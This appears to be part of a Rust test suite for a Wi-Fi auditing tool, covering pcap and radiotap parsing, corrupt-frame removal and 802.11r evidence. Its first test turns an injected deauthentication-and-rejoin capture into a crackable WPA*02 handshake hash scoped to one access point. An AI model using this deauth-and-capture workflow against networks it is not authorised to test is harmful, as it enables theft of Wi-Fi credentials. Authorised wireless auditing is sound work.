    fn turns_a_real_deauth_rejoin_into_a_scoped_hash() {
        // inj.pcap was recorded BY the inject process (no blind spot) and join.pcap caught the tail
        // of the reconnect; together they are the exact input native_handshake feeds hcxpcapngtool.
        let inj = recorded("inj.pcap");
        let join = recorded("join.pcap");
        let work = std::env::temp_dir().join(format!("wa-native-test-{}", std::process::id()));
        fs::create_dir_all(&work).unwrap();
        let (hashes, conv) = to_22000(&[&inj, &join], &work);
        let scoped = scope_22000(&hashes, REAL_TARGET);
        let _ = fs::remove_dir_all(&work);
        // Do NOT assert on the word "error" in this output: hcxpcapngtool's benign informational
        // lines include "EAPOL ANONCE error corrections (NC)...... not detected". The real signal is
        // whether a scoped hash came out, which is asserted below.
        assert!(
            !conv.contains("Cannot open") && !conv.contains("ERROR: cannot"),
            "hcxpcapngtool could not process the captures: {conv}"
        );
        assert!(!scoped.is_empty(), "no hash scoped to the target; full output:\n{hashes}");
        assert!(scoped.iter().all(|l| l.starts_with("WPA*02*")), "expected a 4-way handshake");
        // and nothing for a different BSS may survive scoping
        assert!(scope_22000(&hashes, "de:ad:be:ef:00:01").is_empty());
    }

    /// radiotap with present bits 0 (TSFT) and 1 (Flags): 8 + 8 + 1 = 17 bytes, Flags at offset 16.
    fn rt_frame(bad: bool, tsft: bool) -> Vec<u8> {
        let present = if tsft { 0x3u32 } else { 0x2u32 };
        let itlen: u16 = if tsft { 17 } else { 9 };
        let mut p = vec![0u8; itlen as usize + 24];
        p[2..4].copy_from_slice(&itlen.to_le_bytes());
        p[4..8].copy_from_slice(&present.to_le_bytes());
        if bad {
            p[if tsft { 16 } else { 8 }] = 0x40;
        }
        p
    }

    fn pcap_of(linktype: u32, frames: &[Vec<u8>]) -> Vec<u8> {
        let mut b: Vec<u8> = vec![0xd4, 0xc3, 0xb2, 0xa1];
        b.extend_from_slice(&2u16.to_le_bytes());
        b.extend_from_slice(&4u16.to_le_bytes());
        b.extend_from_slice(&0u32.to_le_bytes());
        b.extend_from_slice(&0u32.to_le_bytes());
        b.extend_from_slice(&65535u32.to_le_bytes());
        b.extend_from_slice(&linktype.to_le_bytes());
        for (i, f) in frames.iter().enumerate() {
            b.extend_from_slice(&(1_700_000_000u32 + i as u32 * 2).to_le_bytes());
            b.extend_from_slice(&(i as u32 * 1000).to_le_bytes());
            b.extend_from_slice(&(f.len() as u32).to_le_bytes());
            b.extend_from_slice(&(f.len() as u32).to_le_bytes());
            b.extend_from_slice(f);
        }
        b
    }

    #[test]
    fn fast_transition_is_read_off_the_frame_and_not_inferred_from_silence() {
        // The claim this replaces was a hedge forced by a missing tshark field. Elements are in the
        // frame, so the tool can now answer it: FTIE is tag 55, Mobility Domain 54, RSNXE 191.
        let ap = [0xe0u8, 0x63, 0xda, 0x28, 0xa5, 0xce];
        let ie = |tag: u8, v: &[u8]| -> Vec<u8> {
            let mut o = vec![tag, v.len() as u8];
            o.extend_from_slice(v);
            o
        };
        let mgmt = |sub: u8, fixed: usize, ies: &[u8]| -> Vec<u8> {
            let mut f: Vec<u8> = vec![sub << 4, 0, 0, 0]; // FC is little-endian: subtype is bits 4-7
            f.extend_from_slice(&[0u8; 6]);
            f.extend_from_slice(&[1u8; 6]);
            f.extend_from_slice(&ap);
            f.extend_from_slice(&0u16.to_le_bytes());
            f.resize(24 + fixed, 0);
            f.extend_from_slice(ies);
            f
        };
        let cat = |parts: &[Vec<u8>]| -> Vec<u8> {
            let mut o = Vec::new();
            for p in parts {
                o.extend_from_slice(p);
            }
            o
        };
        // RSNXE payload: 2-byte PMKID count, then two 16-octet PMKIDs
        let mut x = vec![2u8, 0];
        x.extend_from_slice(&[0xaau8; 32]);
        let assoc = mgmt(
            0,
            4,
            &cat(&[ie(0, b"LAB_WIFI"), ie(48, &[1, 0, 0x0f, 0xac, 0x02]), ie(191, &x)]),
        );
        let reassoc = mgmt(
            2,
            10,
            &cat(&[ie(55, &[3, 0, 0]), ie(54, &[0x11, 0x22]), ie(0, b"LAB_WIFI")]),
        );
        // A beacon carrying an FTIE is the AP advertising FT, not a join: it must not count.
        let beacon = mgmt(8, 12, &ie(55, &[3, 0, 0]));
        let bytes = pcap_of(105, &[assoc, reassoc, beacon]);
        let dir = std::env::temp_dir().join(format!("wa-ft-{}", std::process::id()));
        fs::create_dir_all(&dir).unwrap();
        let p = dir.join("ft.pcap");
        fs::write(&p, &bytes).unwrap();

        let e = ft_evidence(&p, Some("02:00:5e:10:00:a3"));
        assert_eq!(
            e,
            FtEvidence {
                assoc: 1,
                reassoc: 1,
                readable: 2,
                ft_frames: 1,
                ftie: 1,
                mdid: 1,
                rsnxe: 1,
                pmkids: 2,
            }
        );
        // ONE FT join out of two readable ones is the mixed case, and it is deliberately not the
        // definitive verdict: management frames are unauthenticated, and a single frame cannot
        // establish a property of the AP.
        assert!(!e.all_fast_transition(), "one of two is not 'all'");
        assert!(e.mixed(), "{e:?}");
        // Scoping to another BSS must produce nothing, not the neighbour's evidence.
        assert_eq!(ft_evidence(&p, Some("de:ad:be:ef:00:01")).joins(), 0);

        // A join frame whose elements run past the capture is counted as a join and NOT as readable:
        // "no FTIE" from a truncated walk is not evidence of absence.
        let truncated = mgmt(0, 4, &[48u8, 200, 1, 2, 3]);
        fs::write(&p, pcap_of(105, &[truncated.clone(), truncated])).unwrap();
        let e2 = ft_evidence(&p, Some("02:00:5e:10:00:a3"));
        assert_eq!((e2.joins(), e2.readable, e2.ft_frames), (2, 0, 0), "{e2:?}");
        assert!(!e2.all_fast_transition() && !e2.mixed(), "nothing is readable");
        assert!(
            explain_join_traffic(&JoinTraffic { eapol: 0, auth: 0, reassoc: 2 }, &e2)
                .contains("cannot say"),
            "a window with no readable join must not pick a cause"
        );

        // Two clean non-FT joins: that IS evidence of absence, and the other answer.
        let plain = mgmt(2, 10, &ie(0, b"x"));
        fs::write(&p, pcap_of(105, &[plain.clone(), plain])).unwrap();
        let e3 = ft_evidence(&p, Some("02:00:5e:10:00:a3"));
        assert_eq!((e3.readable, e3.ft_frames), (2, 0));
        assert!(explain_join_traffic(
            &JoinTraffic { eapol: 0, auth: 1, reassoc: 2 }, &e3
        )
        .contains("802.11r is not the reason"));

        // And two readable FT joins is the case the definitive sentence is for.
        let fast = mgmt(2, 10, &cat(&[ie(55, &[3, 0, 0]), ie(54, &[1, 2])]));
        fs::write(&p, pcap_of(105, &[fast.clone(), fast])).unwrap();
        let e4 = ft_evidence(&p, Some("02:00:5e:10:00:a3"));
        assert!(e4.all_fast_transition(), "{e4:?}");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_rsnxe_length_is_capped_by_what_the_frame_holds() {
        // A corrupt count must not become a "PMKID offered" verdict on its own.
        assert_eq!(rsnxe_pmkids(&[2, 0]), 0, "count without the bytes to back it");
        assert_eq!(rsnxe_pmkids(&[9, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), 1);
        assert_eq!(rsnxe_pmkids(&[1, 0]), 0);
        assert_eq!(rsnxe_pmkids(&[0, 0]), 0);
        assert_eq!(rsnxe_pmkids(&[1]), 0, "shorter than the count field");
        // find_ie stops at a truncated element instead of running past the capture
        let ies = [48u8, 200, 1, 2, 3];
        assert_eq!(find_ie(&ies, 48), None);
        assert_eq!(find_ie(&[191, 2, 9, 0], 191).map(|v| rsnxe_pmkids(v)), Some(0));
    }

    #[test]
    fn tx_status_is_read_from_the_drivers_own_punctuated_line() {
        // Verbatim from `uwifi inject` on this card. A comma left in the comparison made every real
        // run report "tx status not reported by the driver".
        let l = "sent 4 frames in 1.7s, 4 status reports, 0 acked, 0 waits for queue space; \
                 received 4902 frames\n";
        assert_eq!(parse_tx_ack(l), Some((4, 0)));
        let a = "sent 20 frames in 2.6s, 20 status reports, 17 acked, 0 waits for queue space; \
                 received 813 frames\n";
        assert_eq!(parse_tx_ack(a), Some((20, 17)));
        assert_eq!(parse_tx_ack("Injecting on 124\n"), None);
        assert_eq!(parse_tx_ack("status reports acked\n"), None, "words without numbers");
    }

    #[test]
    fn a_namespaced_radiotap_header_is_walked_past_its_whole_present_chain() {
        // The first 16 bytes of a real frame from this driver, verbatim: revision 0, pad 0, length 30,
        // then THREE present words (each with bit 31 set except the last). A reader that assumes fields
        // start right after the first word lands on 0x20 - the channel flags, not the radiotap flags -
        // and concludes no frame in the file is corrupt.
        let head = [
            0x00u8, 0x00, 0x1e, 0x00, 0x2e, 0x40, 0x00, 0xa0, 0x20, 0x08, 0x00, 0xa0, 0x20, 0x08, 0x00,
            0x00,
        ];
        let mut pkt = head.to_vec();
        // The fields, first byte of each: flags 0x00, rate 2 (= 1 Mbps), channel 0x0985 = 2437 MHz.
        pkt.extend_from_slice(&[0x00, 0x02, 0x85, 0x09]);
        pkt.resize(30, 0);
        assert_eq!(radiotap_flags_off(&pkt), Some(16));
        assert!(!frame_is_corrupt(&pkt), "channel flags 0x20 must not read as bad FCS");
        pkt[16] = 0x40;
        assert!(frame_is_corrupt(&pkt), "the bad-FCS bit is at the end of the chain, not the textbook offset");
    }

    #[test]
    fn corrupt_frames_are_removed_before_anything_counts_or_converts_them() {
        // Measured on the live card: 584 of 4796 frames in a 60 s window arrived flagged as bad FCS,
        // and EVERY auth, (re)association and EAPOL frame in that capture was one of them. A bit error
        // in an 802.11 header decodes into a plausible frame with plausible-looking MACs, so the counts
        // the tool reports were fabricated. This is the guard against reporting them again.
        let good = rt_frame(false, true);
        let bad = rt_frame(true, true);
        let b = pcap_of(127, &[good.clone(), bad.clone(), good.clone()]);
        let (out, kept, dropped) = strip_corrupt_frames(&b).expect("a radiotap pcap");
        assert_eq!((kept, dropped), (2, 1), "wrong frames removed");
        let (lt, frames) = read_pcap_any(&out).unwrap();
        assert_eq!(lt, 127, "the linktype must survive, or tshark stops decoding 802.11");
        assert_eq!(frames.len(), 2);
        assert!(frames.iter().all(|f| !frame_is_corrupt(f)), "a flagged frame survived");
        assert!(frames.iter().all(|f| f == &good), "an unflagged frame was altered");
        // Records are copied byte for byte: the surviving timestamps are the originals (0 and 2 s),
        // not re-synthesised. Rewriting them would make a capture look like one burst.
        let ts = |off: usize| u32::from_le_bytes([out[off], out[off + 1], out[off + 2], out[off + 3]]);
        let second = 24 + 16 + good.len(); // the surviving second record, with the middle one gone
        assert_eq!((ts(24), ts(second)), (1_700_000_000, 1_700_000_004));
        assert_eq!((ts(28), ts(second + 4)), (0, 2000), "sub-second timestamps were lost");
    }

    #[test]
    fn the_flags_field_is_found_whether_or_not_tsft_precedes_it() {
        // present bit 0 is TSFT (8 bytes, 8-aligned), so Flags sits at 16 with it and at 8 without.
        assert_eq!(radiotap_flags_off(&rt_frame(false, true)), Some(16));
        assert_eq!(radiotap_flags_off(&rt_frame(false, false)), Some(8));
        assert!(frame_is_corrupt(&rt_frame(true, true)), "flag at 16 missed");
        assert!(frame_is_corrupt(&rt_frame(true, false)), "flag at 8 missed");
        assert!(!frame_is_corrupt(&rt_frame(false, true)));
        assert!(!frame_is_corrupt(&rt_frame(false, false)));
        // A header without a Flags field has nothing to consult; so does a plain 802.11 frame, which
        // must never be guessed at from bytes that happen to look like a radiotap header.
        let no_flags = {
            let mut p = vec![0u8; 24];
            p[2..4].copy_from_slice(&8u16.to_le_bytes());
            p
        };
        assert_eq!(radiotap_flags_off(&no_flags), None);
        assert!(!frame_is_corrupt(&no_flags));
        assert_eq!(strip_corrupt_frames(&pcap_of(105, &[vec![0x00, 0x00, 0x00, 0x00]])), None);
    }

    #[test]
    #[ignore = "needs /tmp/uwifi-cap recorded from the MT7612U on 2026-11-29 and 2026-11-30"]
    fn the_recorded_joins_used_no_fast_transition_at_all() {
        // Measured against a second implementation (a standalone Python IE walker) that produced these
        // same numbers. join.pcap is the capture that DID yield a working WPA*02 hash on 2026-11-29:
        // two clean association requests, no FTIE, no MDID, no RSNXE. So the "probably 802.11r" story
        // told earlier that day is disproved on the very file that worked - the handshakes there were
        // ordinary 4-way exchanges, and the empty windows today contain no readable join frame at all.
        let j = ft_evidence(&recorded("join.pcap"), None);
        assert_eq!((j.assoc, j.reassoc), (2, 0), "join.pcap: {j:?}");
        assert_eq!((j.ftie, j.mdid, j.rsnxe, j.pmkids), (0, 0, 0, 0), "{j:?}");
        assert!(!j.all_fast_transition() && !j.mixed());
        let l = ft_evidence(&recorded("live.pcap"), None);
        assert_eq!((l.assoc, l.reassoc), (10, 0), "live.pcap: {l:?}");
        assert_eq!((l.ftie, l.mdid), (0, 0), "{l:?}");
        // today's ch6 window: after the corrupt frames go, no join frame remains
        let p = ft_evidence(&recorded("passive6.pcap"), None);
        assert_eq!(p, FtEvidence::default(), "passive6 still reports joins: {p:?}");
    }

    #[test]
    #[ignore = "needs /tmp/uwifi-cap/passive6.pcap (60 s on ch6, 2026-11-30)"]
    fn today_capture_and_yesterday_fixture_agree_with_tshark() {
        // passive6.pcap is the file where the artifact was found: 4796 frames, 584 flagged, and every
        // auth / (re)association / EAPOL frame inside it was one of the 584.
        let p = recorded("passive6.pcap");
        let bytes = fs::read(&p).unwrap();
        let (_c, kept, dropped) = strip_corrupt_frames(&bytes).expect("radiotap");
        let total = read_pcap_any(&bytes).unwrap().1.len();
        assert_eq!(kept + dropped, total);
        assert_eq!(dropped, 584, "the count measured against tshark on 2026-11-30");
        assert!(kept > 0);
    }

    #[test]
    #[ignore = "needs the captures recorded from the MT7612U on 2026-11-29"]
    fn a_capture_is_cleaned_on_the_way_out_not_only_in_theory() {
        // Wiring, not arithmetic: `capture` must be the place frames get removed, so every consumer
        // (survey, join counts, hcxpcapngtool) sees the same file. Guarding strip_corrupt_frames alone
        // would leave a silently unwired helper.
        let (t, dir) = replay_tools("clean");
        let out = dir.join("cap.pcap");
        let raw = fs::read(recorded("join.pcap")).unwrap();
        let before = strip_corrupt_frames(&raw).expect("uwifi writes radiotap").2;
        assert!(before > 0, "the fixture carries no corrupt frames, so this guard would be vacuous");
        let st = capture(&t, Some(1), 2, "PL", &out).expect("the replay helper produces a capture");
        assert_eq!(st.dropped, before as u64, "capture() removed a different number than it found");
        let after = fs::read(&out).unwrap();
        assert_eq!(
            strip_corrupt_frames(&after).expect("still radiotap").2,
            0,
            "the pcap on disk still carries frames the radio flagged"
        );
        let kept = read_pcap_any(&after).unwrap().1.len();
        assert_eq!(kept + before, read_pcap_any(&raw).unwrap().1.len(), "frames went missing");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    #[ignore = "needs the captures recorded from the MT7612U on 2026-11-29"]
    fn our_corrupt_frame_count_agrees_with_tsharks_radiotap_parser() {
        // Two independent implementations of "read one byte out of a radiotap header": ours and
        // Wireshark's. If the offset arithmetic is off by a field, the counts diverge immediately.
        let p = recorded("join.pcap");
        let bytes = fs::read(&p).unwrap();
        let (_clean, kept, dropped) = strip_corrupt_frames(&bytes).expect("uwifi writes radiotap");
        let total = read_pcap_any(&bytes).unwrap().1.len();
        assert_eq!(kept + dropped, total, "frames went missing during the rewrite");
        assert!(dropped > 0, "the fixture carries no corrupt frames, so this guard would be vacuous");
        let t = PathBuf::from("tshark");
        let args: Vec<String> = vec![
            "-r".into(),
            p.display().to_string(),
            "-Y".into(),
            "radiotap.flags.badfcs == 1".into(),
            "-T".into(),
            "fields".into(),
            "-e".into(),
            "frame.number".into(),
        ];
        let (o, e, ok) = capped(&t, &args, Duration::from_secs(120));
        assert!(ok, "tshark failed to cross-check: {e}");
        let theirs = o.lines().filter(|l| !l.trim().is_empty()).count();
        assert_eq!(theirs, dropped, "our radiotap offset arithmetic disagrees with tshark");
    }
}
